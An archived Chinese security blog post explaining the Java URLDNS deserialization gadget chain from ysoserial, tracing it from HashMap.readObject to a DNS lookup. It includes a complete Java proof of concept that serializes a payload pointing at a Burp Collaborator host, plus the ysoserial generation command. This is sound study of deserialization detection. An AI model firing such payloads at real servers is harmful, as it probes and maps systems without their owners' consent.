---
title: URLDNS链
author: symv1a,symv1a@163.com
blog_name: symv1a
blog_url: https://symya.github.io/
source_url: https://symya.github.io/post/urldns-chain-2q4soe.html
published_at: '2025-11-16'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- java
- web安全
summary: URLDNS链前言 项目地址：ysoserial/src/main/java/ysoserial/payloads/URLDNS.java at master · frohoff/ysoserial (github.com)
  URLDNS是ysoserial中的一条利用链，通常用于检测是否存在Java反序列化漏洞，特点...
license: 版权归原作者所有
content_hash: sha256:d662c2091966017b84f2af56fc6dbe977b5aa523319bc3d441457c12f0393791
---

> **原文标题**：URLDNS链
> **作者 / 博客**：symv1a,symv1a@163.com（[symv1a](https://symya.github.io/)）
> **原文链接**：<https://symya.github.io/post/urldns-chain-2q4soe.html>
> **发布日期**：2025-11-16 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 前言

---

项目地址：
[ysoserial/src/main/java/ysoserial/payloads/URLDNS.java at master · frohoff/ysoserial (github.com)](https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/URLDNS.java)

`URLDNS`是`ysoserial`中的一条利用链，通常用于检测是否存在`Java`反序列化漏洞，特点：

- 只能发起dns请求，不能进行其他利用
- 目标无回显
- 使⽤用Java内置的类构造，对第三⽅方库没有依赖

# 原理分析

---

官方给的Gadget Chain:

```
*     HashMap.readObject()
*       HashMap.putVal()
*         HashMap.hash()
*           URL.hashCode()
```

我们正着来走一遍
先跟进`HashMap`​类，是一个可序列化的类，其重写了`readObject()`​方法，然后通过一个for循环`K key = (K) s.readObject();`​进行反序列化。然后调用`putVal()`​函数，在其中调用hash(key)。
​

![image.png](./images/01.webp)

![image.png](./images/02.webp)

当`key != null`​时，调用`hashCode()`​函数。这里的 key 是可控的，就是传入的 `java.net.URL`​
​

![image.png](./images/03.webp)

而在`java.net.URL`​类中，首先`URL`​类是一个可反序列化的类。
​

![image.png](./images/04.webp)

​`URL`​类中存在`hashCode()`​方法，由于`hashCode`​的值默认为`-1`​，因此会执行`hashCode = handler.hashCode(this);`

![image.png](./images/05.webp)

跟进`hashCode()`​，发现其调用了一个`getHostAddress(u)`​，其作用为解析域名，从而发起`DNS`​请求。我们再往下跟进，确认一下。
​

![image.png](./images/06.webp)

跟进`getHostAddress(u)`​
​

![image.png](./images/07.webp)

调用了`URL`​的`getHostAddress()`​，继续跟进
​

![image.png](./images/08.webp)

在`InetAddress.getByName(host)`​中，跟进主机名获取对应的`InetAddress`​实例，这个过程就涉及到了`DNS`请求。

# 利用

---

这条链子非常简单，在利用这一部分我分成了两块，首先我们先尝试自行利用，然后再去看看ysoserial这个项目的利用。

## 自行利用

bp Collaborator，用于接受dns请求

注意这里的 `key` 以及 `value` 是从 tab 中取的，而 tab 的值即 `HashMap` 中 table 的值。
想要修改 table 的值，就需要调用 `HashMap#put` 方法，而 HashMap#put 方法中也会对 key 调用一次 hash 方法，所以这里也会产生一次 dns 查询
为了避免这次 dns 查询，我们将 hashCode 设置不为 `-1` 的其他值

完整poc

```java
public class urlTest {
    public static void serialize(Object obj)  throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("D:\\project\\javasec\\serialize\\test1.ser"));
        oos.writeObject(obj);
    }
    public static Object unserilaize(String filename) throws IOException,ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
    public static void main(String[] args) throws Exception {
        HashMap<URL,Integer> map = new HashMap<URL,Integer>();
        URL url = new URL("http://qd7hleapt7utrzq9oy5yyk8m1d74vujj.oastify.com");
        Class c = url.getClass();
        Field hashcodeField = c.getDeclaredField("hashCode");
        hashcodeField.setAccessible(true);
        hashcodeField.set(url,1);  //不为-1即可
        map.put(url,1);
        //改回-1
        hashcodeField.set(url,-1);
        serialize(map);
        unserilaize("D:\\project\\javasec\\serialize\\test1.ser");
    }
}
```

![image.png](./images/09.webp)

注意！
在jdk17+已经不能直接通过 `setAccessible`来访问私有属性了。

## ysoserial直接利用URLDNS链

将ysoserial项目 git clone 下来，咱们直接调试jar源代码。局部调试，在源代码中调用特定class文件的main函数进行调试。

ysoserial项目是由 maven 构建的，我们查看pom.xml文件，其中存在 `<mainClass>`​，表明 `ysoserial.GeneratePayload`​ 就是主类。
​

![image.png](./images/10.webp)

由于在ysoserial中所有payload生成接口都可以从`ysoserial.GeneratePayload`进入，我们可以调用该类的main函数同时指定参数，进入任意payload生成模块。

我们再来看看GeneratePayload的main函数
​

![image.png](./images/11.webp)

检查传递的命令行参数数量是否为2，然后分别存储从命令行输入的payload类型和命令。

如果此时直接开始调试只能在 console 中看到输出 usage 页面，ysoserial 需要添加参数来运行指定的 payloads 模块。

所以需要修改默认参数为上述所说，修改路径/方法如下。打开 IDEA 右上角的 `Edit Configurations...`

![image.png](./images/12.webp)

以上方法主要是调试整个程序，调试其他项目的思想大致如此。

*ysoserial 可以不用单独调试，这里主要是为了记录方法/思想，以后遇到其他项目时就知道该怎么去调试了。*

细看ysoserial的URLDNS

在渗透测试中，如果对着服务器打一发JAVA反序列化payload，而没有任何回应，往往就不知道问题出在了哪里

1. 打成功了，只是对方机器不能出网？
2. 还是对面JAVA环境与payload版本不一样，改改就可以？
3. 还是对方没有用这个payload利用链的所需库？利用链所需库的版本不对？换换就可以？
4. 还是…以上做的都是瞎操作，这里压根没有反序列化readobject点QAQ

而URLDNS模块正是解决了以上疑惑的最后一个，确认了readobject反序列化利用点的存在。不至于payload改来改去却发现最后是因为压根没有利用点所以没用。同时因为这个利用链不依赖任何第三方库，没有什么限制。

如果目标服务器存在反序列化动作（readobject），处理了我们的输入，同时按照我们给定的URL地址完成了DNS查询，我们就可以确认是存在反序列化利用点的。

从JAVA反序列化RCE的三要素（readobject反序列化利用点 + 利用链 + RCE触发点）来说，是通过（readobject反序列化利用点 + DNS查询）来确认readobject反序列化利用点的存在。

ysoserial payload生成命令：`java -jar ysoserial.jar URLDNS "自己能够查询DNS记录的域名"`

参考：
[ysoserial/src/main/java/ysoserial/payloads/URLDNS.java at master · frohoff/ysoserial (github.com)](https://github.com/frohoff/ysoserial/blob/master/src/main/java/ysoserial/payloads/URLDNS.java)
[Java安全学习—URLDNS链 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/327710.html)
[URLDNS链详解 - N1Rvana’s Blog (nlrvana.github.io)](https://nlrvana.github.io/urldns%E9%93%BE%E8%AF%A6%E8%A7%A3/)
[JAVA反序列化-ysoserial-URLDNS-安全客 - 安全资讯平台 (anquanke.com)](https://www.anquanke.com/post/id/201762#h2-5)
[理解Java反序列化-ysoserial URLDNS | Seikei’s Blog (s31k31.github.io)](https://s31k31.github.io/2019/12/06/Understand-Java-Deserialization-Ysoserial-URLDNS/#%E5%9B%9B%E3%80%81%E6%9E%84%E9%80%A0%E5%88%A9%E7%94%A8%E9%93%BE)
知识星球-代码审计：Java安全漫谈 – 08.反序列化篇(2)
